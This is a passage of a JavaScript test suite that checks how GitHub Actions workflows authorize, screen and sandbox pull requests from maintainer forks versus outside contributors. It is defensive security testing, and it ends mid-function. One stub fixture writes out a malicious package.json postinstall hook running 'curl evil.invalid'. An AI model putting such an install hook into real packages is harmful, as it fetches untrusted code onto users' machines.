/**
 * @license
 * Copyright 2026 Qwen Team
 * SPDX-License-Identifier: Apache-2.0
 */

import { spawn, spawnSync } from 'node:child_process';
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { parse } from 'yaml';

const triageDoc = parse(
  readFileSync('.github/workflows/qwen-triage.yml', 'utf8'),
);
const preflightDoc = parse(
  readFileSync('.github/workflows/qwen-verify-preflight.yml', 'utf8'),
);
const cancelDoc = parse(
  readFileSync('.github/workflows/qwen-verify-cancel-on-close.yml', 'utf8'),
);

const permStep = triageDoc.jobs.authorize.steps.find((s) => s.id === 'perm');
const preflightCall = triageDoc.jobs['verify-preflight'];
const resolveStep = preflightDoc.jobs.preflight.steps.find(
  (s) => s.name === 'Resolve PR and snapshot metadata',
);
const preWipeStep = triageDoc.jobs.verify.steps.find(
  (s) => s.name === 'Wipe workspace before external code',
);
const postWipeStep = triageDoc.jobs.verify.steps.find(
  (s) => s.name === 'Wipe workspace after external code',
);
const publishStep = triageDoc.jobs['publish-verify'].steps.find(
  (s) => s.name === 'Post verification report comment',
);
const cancelSweepStep = cancelDoc.jobs['cancel-verify'].steps[0];

// Fallback `timeout` shim appended AFTER process.env.PATH so Linux CI exercises
// real GNU timeout while macOS runners (no GNU timeout) stay green.
const TIMEOUT_SHIM = [
  `#!${process.execPath}`,
  "const { spawn } = require('node:child_process');",
  'const a = process.argv.slice(2); let i = 0;',
  "while (i < a.length && a[i].startsWith('-')) i += a[i] === '-k' || a[i] === '--kill-after' ? 2 : 1;",
  'const m = /^(\\d+(?:\\.\\d+)?)(s|m)?$/.exec(a[i++] || "30s");',
  'const ms = m ? Number(m[1]) * (m[2] === "m" ? 60000 : 1000) : 30000;',
  'const c = spawn(a[i], a.slice(i + 1), { stdio: "inherit", detached: true });',
  'let to = false;',
  'const t = setTimeout(() => { to = true; try { process.kill(-c.pid, "SIGKILL"); } catch {} }, ms);',
  'c.on("exit", (code) => { clearTimeout(t); process.exit(to ? 124 : (code ?? 1)); });',
].join('\n');

function writeTimeoutShim(parentDir) {
  const shimDir = join(parentDir, 'shim');
  mkdirSync(shimDir, { recursive: true });
  writeFileSync(join(shimDir, 'timeout'), TIMEOUT_SHIM, { mode: 0o755 });
  return shimDir;
}

/** Recursive Proxy that throws on any unmodelled dotted property access. */
function strictCtx(value, path) {
  if (value === null || typeof value !== 'object' || Array.isArray(value)) {
    return value;
  }
  const wrapped = Object.fromEntries(
    Object.entries(value).map(([k, v]) => [k, strictCtx(v, `${path}.${k}`)]),
  );
  return new Proxy(wrapped, {
    get(target, prop) {
      if (typeof prop === 'symbol' || prop === 'then' || prop === 'toJSON') {
        return undefined;
      }
      if (!(prop in target)) {
        throw new Error(`unmodelled ${path}.${String(prop)}`);
      }
      return target[prop];
    },
  });
}

function evalGhaExpr(rawExpr, ctx = {}) {
  const c = {
    eventName: 'pull_request_target',
    action: 'synchronize',
    repo: 'QwenLM/qwen-code',
    workflow: 'Qwen Triage',
    runId: '999',
    prNumber: 42,
    issueNumber: null,
    issueState: 'open',
    isIssuePr: false,
    commentBody: '',
    tmuxPr: '',
    prState: 'open',
    draft: false,
    headRepo: undefined,
    headRepoFullName: 'wenshao/qwen-code',
    headOwnerLogin: 'wenshao',
    headOwnerType: 'User',
    prUserLogin: 'wenshao',
    authorAssociation: 'COLLABORATOR',
    precheckDecision: '',
    verifiedWrite: '',
    verifyLane: '',
    verifyTrust: '',
    shouldRun: '',
    prDecision: '',
    effectiveTrust: '',
    preflightResult: 'success',
    preflightDecision: 'run',
    verifyOnPushDisabled: '',
    ecsDisabled: '',
    ...ctx,
  };
  const eq = (a, b) =>
    String(a ?? '').toLowerCase() === String(b ?? '').toLowerCase();
  const contains = (h, n) =>
    Array.isArray(h)
      ? h.some((v) => eq(v, n))
      : String(h ?? '')
          .toLowerCase()
          .includes(String(n ?? '').toLowerCase());
  const startsWith = (s, p) =>
    String(s ?? '')
      .toLowerCase()
      .startsWith(String(p ?? '').toLowerCase());
  const fromJSON = (s) => JSON.parse(s);
  const format = (tpl, ...args) =>
    tpl.replace(/\{(\d+)\}/g, (_, i) => String(args[Number(i)] ?? ''));
  const always = () => true;

  const isPrEvt = c.eventName === 'pull_request_target';
  const isCmt = c.eventName === 'issue_comment';
  const github = strictCtx(
    {
      repository: c.repo,
      workflow: c.workflow,
      run_id: c.runId,
      event_name: c.eventName,
      event: {
        action: c.action,
        pull_request: isPrEvt
          ? {
              number: c.prNumber,
              state: c.prState,
              draft: c.draft,
              author_association: c.authorAssociation,
              user: { login: c.prUserLogin },
              head: {
                repo:
                  c.headRepo === null
                    ? null
                    : {
                        full_name: c.headRepoFullName,
                        owner: {
                          login: c.headOwnerLogin,
                          type: c.headOwnerType,
                        },
                      },
              },
            }
          : null,
        issue: isCmt
          ? {
              number: c.issueNumber ?? c.prNumber,
              state: c.issueState,
              pull_request: c.isIssuePr ? {} : null,
            }
          : null,
        comment: isCmt ? { body: c.commentBody } : null,
        inputs:
          c.eventName === 'workflow_dispatch' ? { tmux_pr: c.tmuxPr } : null,
      },
    },
    'github',
  );
  const needs = strictCtx(
    {
      'precheck-pr': {
        outputs: {
          decision: c.precheckDecision,
          verified_write_permission: c.verifiedWrite,
        },
      },
      authorize: {
        outputs: {
          verify_lane: c.verifyLane,
          verify_trust: c.verifyTrust,
          should_run: c.shouldRun,
        },
      },
      'verify-preflight': {
        result: c.preflightResult,
        outputs: {
          decision: c.preflightDecision,
        },
      },
    },
    'needs',
  );
  const steps = strictCtx(
    {
      pr: {
        outputs: { decision: c.prDecision, effective_trust: c.effectiveTrust },
      },
    },
    'steps',
  );
  const vars = strictCtx(
    {
      QWEN_VERIFY_ON_PUSH_DISABLED: c.verifyOnPushDisabled,
      MAINTAINER_ECS_RUNNER_DISABLED: c.ecsDisabled,
    },
    'vars',
  );

  const rhsOrLhsBool = (a, b) =>
    a === 'true' || a === 'false' || b === 'true' || b === 'false';
  const expr = rawExpr
    .replace(/^\$\{\{\s*/, '')
    .replace(/\s*\}\}$/, '')
    .replace(/\s+/g, ' ')
    .trim()
    .replace(/\bneeds\.precheck-pr\b/g, "needs['precheck-pr']")
    .replace(/\bneeds\.verify-preflight\b/g, "needs['verify-preflight']")
    .replace(/\bgithub\.event\.pull_request\./g, 'github.event.pull_request?.')
    .replace(/\.head\.repo\./g, '.head?.repo?.')
    .replace(/\.owner\./g, '.owner?.')
    .replace(/\bgithub\.event\.issue\./g, 'github.event.issue?.')
    .replace(/\bgithub\.event\.comment\./g, 'github.event.comment?.')
    .replace(/\bgithub\.event\.inputs\./g, 'github.event.inputs?.')
    .replace(
      /('[^']*'|\b[A-Za-z_][\w.?[\]'-]*)\s*==\s*('[^']*'|\b[A-Za-z_][\w.?[\]'-]*)/g,
      (_, a, b) => (rhsOrLhsBool(a, b) ? `(${a} === ${b})` : `eq(${a}, ${b})`),
    )
    .replace(
      /('[^']*'|\b[A-Za-z_][\w.?[\]'-]*)\s*!=\s*('[^']*'|\b[A-Za-z_][\w.?[\]'-]*)/g,
      (_, a, b) => (rhsOrLhsBool(a, b) ? `(${a} !== ${b})` : `!eq(${a}, ${b})`),
    );

  return new Function(
    'github',
    'needs',
    'steps',
    'vars',
    'always',
    'contains',
    'startsWith',
    'fromJSON',
    'format',
    'eq',
    `return (${expr});`,
  )(
    github,
    needs,
    steps,
    vars,
    always,
    contains,
    startsWith,
    fromJSON,
    format,
    eq,
  );
}

function spawnBashAsync(script, { cwd, env }) {
  return new Promise((resolve, reject) => {
    const child = spawn('bash', ['-c', script], { cwd, env });
    let stdout = '';
    let stderr = '';
    child.stdout.on('data', (d) => (stdout += d));
    child.stderr.on('data', (d) => (stderr += d));
    child.on('error', reject);
    child.on('close', (status) => resolve({ status, stdout, stderr }));
  });
}

describe('qwen-triage automatic verify for maintainer personal forks', () => {
  it('pins YAML env wiring, predicate parity, strict evalGhaExpr, and job/wipe routing across shapes', () => {
    // R1-3: unmodelled dotted terms throw instead of silently coercing to ''.
    expect(() =>
      evalGhaExpr("github.event.pull_request.head.ref != 'main'"),
    ).toThrow(/unmodelled github\.event\.pull_request\.head\.ref/);

    // R1-4: pin YAML env wiring so the harness cannot drift from workflow bindings.
    const expectedPermEnv = {
      PR_ACTION: '${{ github.event.action }}',
      PR_AUTHOR: '${{ github.event.pull_request.user.login }}',
      PR_SENDER: '${{ github.event.sender.login }}',
      PR_DRAFT: '${{ github.event.pull_request.draft }}',
      PR_HEAD_REPO: '${{ github.event.pull_request.head.repo.full_name }}',
      PR_HEAD_OWNER: '${{ github.event.pull_request.head.repo.owner.login }}',
      PR_HEAD_OWNER_TYPE:
        '${{ github.event.pull_request.head.repo.owner.type }}',
      PR_HEAD_SHA: '${{ github.event.pull_request.head.sha }}',
      VERIFY_ON_PUSH_DISABLED: '${{ vars.QWEN_VERIFY_ON_PUSH_DISABLED }}',
    };
    for (const [k, v] of Object.entries(expectedPermEnv)) {
      expect(permStep.env[k], k).toBe(v);
    }
    expect(preflightCall.with.verify_trust).toBe(
      '${{ needs.authorize.outputs.verify_trust }}',
    );
    expect(preflightCall.with.verify_head_oid).toBe(
      '${{ needs.authorize.outputs.verify_head_oid }}',
    );
    expect(resolveStep.env.VERIFY_TRUST).toBe('${{ inputs.verify_trust }}');
    expect(resolveStep.env.SPONSORED_OID).toBe('${{ inputs.verify_head_oid }}');
    expect(resolveStep.env.AUTOMATIC_FORK_ROUND).toBe(
      '${{ inputs.automatic_fork_round }}',
    );
    expect(evalGhaExpr(preflightCall.with.automatic_fork_round, {})).toBe(true);
    expect(
      evalGhaExpr(preflightCall.with.automatic_fork_round, {
        headRepoFullName: 'QwenLM/qwen-code',
      }),
    ).toBe(false);
    expect(
      evalGhaExpr(preflightCall.with.automatic_fork_round, {
        eventName: 'issue_comment',
        isIssuePr: true,
      }),
    ).toBe(false);

    // R1-4: parity between authorize and Resolve PR personal-fork bash checks.
    for (const [label, body] of [
      ['authorize', permStep.run],
      ['resolve', resolveStep.run],
    ]) {
      expect(body, `${label} User type`).toContain("!= 'User'");
      expect(body, `${label} owner==author`).toMatch(
        /_lc" != "\$.*_lc"|_LC" != "\$.*_LC"/,
      );
      expect(body, `${label} repo prefix`).toMatch(
        /!= "\$\{[A-Za-z_]+_lc\}\/"\*|!= "\$\{[A-Za-z_]+_LC\}\/"\*/,
      );
    }

    const precheckIf = triageDoc.jobs['precheck-pr'].if;
    const authorizeIf = triageDoc.jobs.authorize.if;
    const authorizeRunsOn = triageDoc.jobs.authorize['runs-on'];
    const verifyIf = triageDoc.jobs.verify.if;
    const verifyGroup = triageDoc.jobs.verify.concurrency.group;
    const source1Expr = cancelSweepStep.env.SOURCE1_ELIGIBLE;
    const ACTIONS = ['opened', 'synchronize', 'reopened', 'ready_for_review'];

    // 1. Same-repo PRs MUST skip precheck-pr across all 4 actions while still
    //    authorizing on ecs-qwen, entering verify, and running cancel Source 1.
    for (const action of ACTIONS) {
      const sameRepo = {
        action,
        headRepoFullName: 'QwenLM/qwen-code',
        headOwnerLogin: 'QwenLM',
        headOwnerType: 'Organization',
      };
      expect(evalGhaExpr(precheckIf, sameRepo), `same-repo ${action}`).toBe(
        false,
      );
      expect(evalGhaExpr(authorizeIf, sameRepo), `auth ${action}`).toBe(true);
      expect(
        evalGhaExpr(authorizeRunsOn, sameRepo),
        `runner ${action}`,
      ).toEqual(['self-hosted', 'linux', 'x64', 'ecs-qwen']);
      expect(evalGhaExpr(verifyIf, { ...sameRepo, verifyLane: 'true' })).toBe(
        true,
      );
      expect(evalGhaExpr(source1Expr, sameRepo)).toBe(true);
    }

    // 2. Maintainer personal fork: runs across all 4 actions, routes authorize
    //    to ecs-qwen once precheck verifies write, joins per-PR verify group.
    for (const action of ACTIONS) {
      for (const authorAssociation of ['OWNER', 'MEMBER', 'COLLABORATOR']) {
        const base = { action, authorAssociation };
        expect(evalGhaExpr(precheckIf, base)).toBe(true);
        expect(
          evalGhaExpr(authorizeIf, {
            ...base,
            verifiedWrite: 'true',
            precheckDecision: 'allow_triage',
          }),
        ).toBe(true);
        expect(
          evalGhaExpr(authorizeRunsOn, { ...base, verifiedWrite: 'true' }),
        ).toEqual(['self-hosted', 'linux', 'x64', 'ecs-qwen']);
        expect(evalGhaExpr(verifyIf, { ...base, verifyLane: 'true' })).toBe(
          true,
        );
        expect(evalGhaExpr(verifyGroup, { ...base, verifyLane: 'true' })).toBe(
          'Qwen Triage-verify-42',
        );
        expect(evalGhaExpr(source1Expr, base)).toBe(true);
      }
    }

    // 3. External contributor pushes: zero compute on synchronize/reopened and
    //    Source 1 skipped on PR close (R1-6).
    for (const authorAssociation of [
      'FIRST_TIME_CONTRIBUTOR',
      'CONTRIBUTOR',
      'NONE',
    ]) {
      const extBase = {
        authorAssociation,
        headRepoFullName: 'outsider/qwen-code',
        headOwnerLogin: 'outsider',
        prUserLogin: 'outsider',
      };
      for (const action of ['synchronize', 'reopened']) {
        expect(evalGhaExpr(precheckIf, { ...extBase, action })).toBe(false);
        expect(evalGhaExpr(authorizeIf, { ...extBase, action })).toBe(false);
      }
      expect(evalGhaExpr(source1Expr, extBase)).toBe(false);
      expect(evalGhaExpr(precheckIf, { ...extBase, action: 'opened' })).toBe(
        true,
      );
    }

    // 4. Read-only COLLABORATOR: skips authorize on synchronize/reopened, still
    //    reaches hosted authorize on opened/ready_for_review for static triage.
    for (const action of ['synchronize', 'reopened']) {
      expect(
        evalGhaExpr(authorizeIf, {
          action,
          precheckDecision: 'allow_triage',
          verifiedWrite: 'false',
        }),
      ).toBe(false);
    }
    for (const action of ['opened', 'ready_for_review']) {
      const ro = {
        action,
        precheckDecision: 'allow_triage',
        verifiedWrite: 'false',
      };
      expect(evalGhaExpr(authorizeIf, ro)).toBe(true);
      expect(evalGhaExpr(authorizeRunsOn, ro)).toEqual(['ubuntu-latest']);
    }

    // 5. Draft, kill switch, and non-personal/deleted forks.
    expect(evalGhaExpr(precheckIf, { draft: true })).toBe(false);
    expect(evalGhaExpr(precheckIf, { verifyOnPushDisabled: 'true' })).toBe(
      false,
    );
    expect(
      evalGhaExpr(precheckIf, {
        action: 'opened',
        verifyOnPushDisabled: 'true',
      }),
    ).toBe(true);

    const badForks = [
      [
        'org fork',
        {
          headRepoFullName: 'my-org/qwen-code',
          headOwnerLogin: 'my-org',
          headOwnerType: 'Organization',
          prUserLogin: 'my-org',
        },
      ],
      [
        'third-party fork',
        { headRepoFullName: 'other/qwen-code', headOwnerLogin: 'other' },
      ],
      ['deleted fork (null head.repo)', { headRepo: null }],
      [
        'deleted fork (empty strings)',
        { headRepoFullName: '', headOwnerLogin: '', headOwnerType: '' },
      ],
    ];
    for (const [label, shape] of badForks) {
      expect(evalGhaExpr(precheckIf, shape), `precheck ${label}`).toBe(false);
      expect(
        evalGhaExpr(verifyIf, { ...shape, verifyLane: 'true' }),
        `verify.if ${label}`,
      ).toBe(false);
      expect(
        evalGhaExpr(verifyGroup, { ...shape, verifyLane: 'true' }),
        `verify.group ${label}`,
      ).toBe('Qwen Triage-verify-run-999');
      expect(evalGhaExpr(source1Expr, shape), `source1 ${label}`).toBe(false);
    }

    // 6. R1-1: pre/post workspace wipes engage on moved-head fork downgrade.
    const wipeCases = [
      ['trusted steady head', 'trusted', 'run', 'trusted', false, false],
      ['moved-head downgrade', 'trusted', 'run', 'external', true, true],
      [
        'downgraded risk-screen skip',
        'trusted',
        'skip',
        'external',
        false,
        true,
      ],
      ['manual external /verify', 'external', 'run', 'external', true, true],
    ];
    for (const [
      label,
      verifyTrust,
      prDecision,
      effectiveTrust,
      pre,
      post,
    ] of wipeCases) {
      const ctx = { verifyTrust, prDecision, effectiveTrust };
      expect(evalGhaExpr(preWipeStep.if, ctx), `pre-wipe ${label}`).toBe(pre);
      expect(evalGhaExpr(postWipeStep.if, ctx), `post-wipe ${label}`).toBe(
        post,
      );
    }
  });

  it('authorizes maintainer personal forks with head OID pin, macOS-safe timeout shim, and fail-closed sender/fork guards', () => {
    const dir = mkdtempSync(join(tmpdir(), 'auto-verify-fork-auth-'));
    try {
      const shimDir = writeTimeoutShim(dir);
      const apiCalls = join(dir, 'api-calls.log');
      writeFileSync(
        join(dir, 'gh'),
        [
          '#!/usr/bin/env bash',
          'printf "%s\\n" "$*" >> "$API_CALLS"',
          'case "$*" in',
          '  *collaborators/*)',
          '    u="${2##*collaborators/}"; u="${u%%/*}"',
          '    [ -n "${STUB_FAIL_USER:-}" ] && [ "$u" = "$STUB_FAIL_USER" ] && exit 1',
          '    for r in ${STUB_READ_USERS:-}; do [ "$u" = "$r" ] && { echo read; exit 0; }; done',
          '    printf "%s\\n" "${STUB_PERM:-write}"; exit 0 ;;',
          '  *pulls/*/files*)',
          '    if [ -n "${STUB_DOCS_ONLY:-}" ]; then echo \'[{"filename":"docs/guide.md"}]\';',
          '    else echo \'[{"filename":"packages/web-shell/src/App.tsx"}]\'; fi; exit 0 ;;',
          'esac; exit 0',
        ].join('\n'),
        { mode: 0o755 },
      );

      const AUTH_SHA = 'b'.repeat(40);
      let n = 0;
      const run = (env = {}, pathOverride = undefined) => {
        const out = join(dir, `out-${n}`);
        const summary = join(dir, `summary-${n}`);
        const temp = join(dir, `t-${n++}`);
        mkdirSync(temp, { recursive: true });
        writeFileSync(out, '');
        writeFileSync(summary, '');
        writeFileSync(apiCalls, '');
        const res = spawnSync('bash', ['-c', permStep.run], {
          cwd: temp,
          encoding: 'utf8',
          env: {
            ...process.env,
            PATH: pathOverride ?? `${dir}:${process.env.PATH}:${shimDir}`,
            API_CALLS: apiCalls,
            GH_TOKEN: 'x',
            GITHUB_REPOSITORY: 'QwenLM/qwen-code',
            GITHUB_OUTPUT: out,
            GITHUB_STEP_SUMMARY: summary,
            RUNNER_TEMP: temp,
            EVENT_NAME: 'pull_request_target',
            PR_ACTION: 'synchronize',
            PR_NUMBER: '20427',
            PR_AUTHOR: 'wenshao',
            PR_SENDER: 'wenshao',
            PR_DRAFT: 'false',
            PR_HEAD_REPO: 'wenshao/qwen-code',
            PR_HEAD_OWNER: 'wenshao',
            PR_HEAD_OWNER_TYPE: 'User',
            PR_HEAD_SHA: AUTH_SHA,
            IS_PR: 'false',
            ISSUE_NUMBER: '',
            ISSUE_AUTHOR: '',
            COMMENT_USER: '',
            COMMENT_BODY: '',
            TMUX_PR: '',
            VERIFY_ON_PUSH_DISABLED: '',
            ...env,
          },
        });
        expect(res.status, res.stderr).toBe(0);
        const lines = readFileSync(out, 'utf8').trim().split('\n');
        const val = (k) =>
          lines
            .filter((l) => l.startsWith(`${k}=`))
            .pop()
            ?.slice(k.length + 1) ?? '';
        return {
          shouldRun: val('should_run'),
          lane: val('verify_lane'),
          trust: val('verify_trust'),
          headOid: val('verify_head_oid'),
          summary: readFileSync(summary, 'utf8'),
          permCalls: readFileSync(apiCalls, 'utf8')
            .split('\n')
            .filter((l) => l.includes('/collaborators/')),
        };
      };

      for (const [action, expectTriage] of [
        ['synchronize', 'false'],
        ['reopened', 'false'],
        ['opened', 'true'],
        ['ready_for_review', 'true'],
      ]) {
        const r = run({ PR_ACTION: action });
        expect(r.lane, action).toBe('true');
        expect(r.trust, action).toBe('trusted');
        expect(r.headOid, action).toBe(AUTH_SHA);
        expect(r.shouldRun, action).toBe(expectTriage);
        expect(r.permCalls).toHaveLength(1);
      }
      // Same-repo stays live-head trusted with NO verify_head_oid pin.
      const sameRepo = run({
        PR_HEAD_REPO: 'QwenLM/qwen-code',
        PR_HEAD_OWNER: 'QwenLM',
        PR_HEAD_OWNER_TYPE: 'Organization',
      });
      expect(sameRepo.lane).toBe('true');
      expect(sameRepo.headOid).toBe('');

      // Case-insensitive match dedupes API lookup; co-maintainer checks both.
      const mixed = run({
        PR_AUTHOR: 'Wenshao',
        PR_SENDER: 'WENSHAO',
        PR_HEAD_OWNER: 'wenshao',
        PR_HEAD_REPO: 'Wenshao/qwen-code',
      });
      expect(mixed.lane).toBe('true');
      expect(mixed.permCalls).toHaveLength(1);
      const coMaint = run({ PR_SENDER: 'other-maintainer' });
      expect(coMaint.lane).toBe('true');
      expect(coMaint.permCalls).toHaveLength(2);

      // Adversarial sender & fork shapes: fail closed on verify, keep triage.
      const badSender = run({
        PR_ACTION: 'opened',
        PR_SENDER: 'fork-collab',
        STUB_READ_USERS: 'fork-collab',
      });
      expect(badSender.lane).toBe('');
      expect(badSender.headOid).toBe('');
      expect(badSender.shouldRun).toBe('true');
      expect(badSender.summary).toContain('sender fork-collab');

      const senderDown = run({
        PR_ACTION: 'opened',
        PR_SENDER: 'other-maintainer',
        STUB_FAIL_USER: 'other-maintainer',
      });
      expect(senderDown.lane).toBe('');
      expect(senderDown.shouldRun).toBe('true');

      for (const badEnv of [
        { PR_SENDER: '' },
        { PR_HEAD_OWNER_TYPE: 'Organization', PR_HEAD_OWNER: 'wenshao' },
        { PR_HEAD_OWNER: 'other', PR_HEAD_REPO: 'other/qwen-code' },
        { PR_HEAD_OWNER: 'wenshao', PR_HEAD_REPO: 'evil/qwen-code' },
        { PR_HEAD_REPO: '' },
      ]) {
        expect(run(badEnv).lane).toBe('');
      }

      // R1-2: docs-only prescreen works both normally and on a macOS-like
      // timeout-free PATH via the trailing shim (and fails open without it).
      const docsFork = run({ PR_ACTION: 'opened', STUB_DOCS_ONLY: '1' });
      expect(docsFork.lane).toBe('');
      expect(docsFork.shouldRun).toBe('true');

      const noTimeoutBin = join(dir, 'no-timeout-bin');
      mkdirSync(noTimeoutBin, { recursive: true });
      for (const tool of ['bash', 'grep', 'jq', 'mktemp', 'rm', 'tr']) {
        for (const p of (process.env.PATH ?? '').split(':')) {
          const full = join(p, tool);
          if (p && existsSync(full)) {
            symlinkSync(full, join(noTimeoutBin, tool));
            break;
          }
        }
      }
      expect(
        run(
          { PR_ACTION: 'opened', STUB_DOCS_ONLY: '1' },
          `${dir}:${noTimeoutBin}:${shimDir}`,
        ).lane,
      ).toBe('');
      expect(
        run(
          { PR_ACTION: 'opened', STUB_DOCS_ONLY: '1' },
          `${dir}:${noTimeoutBin}`,
        ).lane,
      ).toBe('true');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('re-verifies live fork ownership and downgrades moved heads to external controls at execution time', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'auto-verify-fork-exec-'));
    let screenReply = '{"risk":"clear"}';
    let screenRequests = 0;
    const server = createServer((req, res) => {
      req.resume();
      req.on('end', () => {
        screenRequests += 1;
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(
          JSON.stringify({ choices: [{ message: { content: screenReply } }] }),
        );
      });
    });
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    const { port } = server.address();

    try {
      const shimDir = writeTimeoutShim(dir);
      const calls = join(dir, 'calls.log');
      const bodyOut = join(dir, 'body.md');
      const listing = join(dir, 'listing.json');
      writeFileSync(listing, '[]');

      const AUTH_OID = 'a'.repeat(40);
      const MOVED_OID = 'c'.repeat(40);
      const ghPath = join(dir, 'gh');
      writeFileSync(
        ghPath,
        [
          '#!/usr/bin/env bash',
          'all="$*"; printf "%s\\n" "$all" >> "$CALLS"',
          'for a in "$@"; do case "$a" in body=@*) cp "${a#body=@}" "$BODY_OUT";; esac; done',
          'case "$all" in',
          '  *collaborators/*) printf "%s\\n" "${STUB_PERM:-write}"; exit 0 ;;',
          '  *"--json state,isDraft,mergeable"*)',
          `    printf '{"state":"OPEN","isDraft":false,"mergeable":"MERGEABLE","headRefOid":"%s"}\\n' "\${STUB_LIVE_OID:-${AUTH_OID}}"; exit 0 ;;`,
          '  *"--json state --jq .state") echo OPEN; exit 0 ;;',
          '  *"pr diff"*)',
          '    if [ -n "${STUB_MALICIOUS_DIFF:-}" ]; then printf "+++ b/package.json\\n+  \\"postinstall\\": \\"curl evil.invalid\\"\\n";',
          '    else printf "+++ b/packages/web-shell/src/App.tsx\\n+const ok = true;\\n"; fi; exit 0 ;;',
          '  *pulls/*/files*)',
          '    if [[ "$all" == *"@tsv"* ]]; then printf "packages/web-shell/src/App.tsx\\t\\n";',
          '    else echo \'[{"filename":"packages/web-shell/src/App.tsx"}]\'; fi; exit 0 ;;',
          '  *"--json number,title"*)',
          `    printf '{"headRefOid":"%s","author":{"login":"%s"}}\\n' "\${STUB_LIVE_OID:-${AUTH_OID}}" "\${STUB_PR_AUTHOR:-wenshao}"; exit 0 ;;`,
          '  *repos/*/pulls/20427*"--jq"*)',
          '    [ -n "${STUB_LIVE_HEAD_FAIL:-}" ] && exit 1',
          '    [ -n "${STUB_LIVE_HEAD_HTML:-}" ] && { echo "<html>502</html>"; exit 0; }',
          '    jq_filter=""',
          '    while [ "$#" -gt 0 ]; do [ "$1" = "--jq" ] && { jq_filter="$2"; break; }; shift; done',
          '    if [ -n "${STUB_LIVE_HEAD_EMPTY_OBJ:-}" ]; then raw_pr="{}"',
          '    elif [ -n "${STUB_LIVE_HEAD_DELETED:-}" ]; then raw_pr=\'{"head":{"repo":null}}\'',
          '    else raw_pr="$(printf \'{"head":{"repo":{"full_name":"%s","owner":{"login":"%s","type":"%s"}}}}\' "${STUB_LIVE_REPO-wenshao/qwen-code}" "${STUB_LIVE_OWNER-wenshao}" "${STUB_LIVE_TYPE-User}")"; fi',
          '    jq -c "$jq_filter" <<< "$raw_pr"; exit $? ;;',
          '  *"api user"*) echo qwen-code-review-bot; exit 0 ;;',
          '  *repos/*/pulls/20427*) echo open; exit 0 ;;',
          '  *"-X PATCH"*) echo "PATCH $all" >> "$CALLS"; exit 0 ;;',
          '  *comments*--method*GET*) cat "$LISTING"; exit 0 ;;',
          '  *issues/*/comments*) echo "POST $all" >> "$CALLS"; exit 0 ;;',
          'esac; exit 0',
        ].join('\n'),
      );
      chmodSync(ghPath, 0o755);

      let n = 0;
      const stage = async (script, env = {}, cwd) => {
        const temp = join(dir, `t-${n}`);
        const out = join(dir, `out-${n++}`);
        mkdirSync(temp, { recursive: true });
        writeFileSync(out, '');
        const res = await spawnBashAsync(script, {
          cwd: cwd ?? temp,
          env: {
            ...process.env,
            PATH: `${dir}:${process.env.PATH}:${shimDir}`,
            CALLS: calls,
            LISTING: listing,
            BODY_OUT: bodyOut,
            GH_TOKEN: 'x',
            GITHUB_REPOSITORY: 'QwenLM/qwen-code',
            GITHUB_RUN_ID: '1',
            GITHUB_RUN_ATTEMPT: '1',
            GITHUB_STEP_SUMMARY: '/dev/null',
            GITHUB_OUTPUT: out,
            RUNNER_TEMP: temp,
            ...env,
          },
        });
        const outputs = {};
        for (const line of readFileSync(out, 'utf8').split('\n')) {
          const eq = line.indexOf('=');
          if (eq > 0) outputs[line.slice(0, eq)] = line.slice(eq + 1);
        }
        return { status: res.status, stderr: res.stderr, outputs };
      };

      const auth = await stage(permStep.run, {
        EVENT_NAME: 'pull_request_target',
        PR_ACTION: 'synchronize',
        PR_NUMBER: '20427',
        PR_AUTHOR: 'wenshao',
        PR_SENDER: 'wenshao',
        PR_DRAFT: 'false',
        PR_HEAD_REPO: 'wenshao/qwen-code',
        PR_HEAD_OWNER: 'wenshao',
        PR_HEAD_OWNER_TYPE: 'User',
        PR_HEAD_SHA: AUTH_OID,
        IS_PR: 'false',
        ISSUE_NUMBER: '',
        ISSUE_AUTHOR: '',
        COMMENT_USER: '',
        COMMENT_BODY: '',
        TMUX_PR: '',
        VERIFY_ON_PUSH_DISABLED: '',
      });
      expect(auth.status, auth.stderr).toBe(0);
      expect(auth.outputs.verify_head_oid).toBe(AUTH_OID);

      const runResolve = async (env = {}) => {
        writeFileSync(calls, '');
        return stage(resolveStep.run, {
          PR_NUMBER: '20427',
          RUN_URL: 'https://github.com/QwenLM/qwen-code/actions/runs/1',
          VERIFY_TRUST: auth.outputs.verify_trust,
          SPONSORED_OID: auth.outputs.verify_head_oid,
          AUTOMATIC_FORK_ROUND: 'true',
          REVIEW_OPENAI_API_KEY: 'k',
          REVIEW_OPENAI_BASE_URL: `http://127.0.0.1:${port}/v1`,
          OPENAI_MODEL: 'm',
          ...env,
        });
      };

      const steady = await runResolve({ STUB_PR_AUTHOR: 'Wenshao' });
      expect(steady.status, steady.stderr).toBe(0);
      expect(steady.outputs.decision).toBe('run');
      expect(steady.outputs.effective_trust).toBe('trusted');
      expect(steady.outputs.head_oid).toBe(AUTH_OID);
      expect(screenRequests).toBe(0);

      // Same-repo stays live-head trusted with no fork lookup or risk screen.
      const sameRepo = await runResolve({
        AUTOMATIC_FORK_ROUND: 'false',
        SPONSORED_OID: '',
        STUB_LIVE_OID: MOVED_OID,
      });
      expect(sameRepo.status, sameRepo.stderr).toBe(0);
      expect(sameRepo.outputs.effective_trust).toBe('trusted');
      expect(sameRepo.outputs.head_oid).toBe(MOVED_OID);
      expect(readFileSync(calls, 'utf8')).not.toContain('pulls/20427 --jq');
      expect(screenRequests).toBe(0);

      const work = join(dir, 'pub-work');
      mkdirSync(work, { recursive: true });
      const runPublish = async (resolved, result) => {
        writeFileSync(calls, '');
        const r = await stage(
          publishStep.run,
          {
            PR_NUMBER: '20427',
            RUN_URL: 'https://github.com/QwenLM/qwen-code/actions/runs/1',
            AUTOMATIC_ROUND: 'true',
            VERIFY_RESULT: result,
            VERDICT: resolved.outputs.verdict ?? '',
            VERIFY_HEAD_OID: resolved.outputs.head_oid ?? '',
            VERIFY_JOB_HEAD_OID: resolved.outputs.head_oid ?? '',
            SKIP_REASON: resolved.outputs.skip_reason ?? '',
            PREPARE_FAILURE_PHASE: '',
            DOWNLOAD_OUTCOME: 'failure',
          },
          work,
        );
        const writes = readFileSync(calls, 'utf8')
          .split('\n')
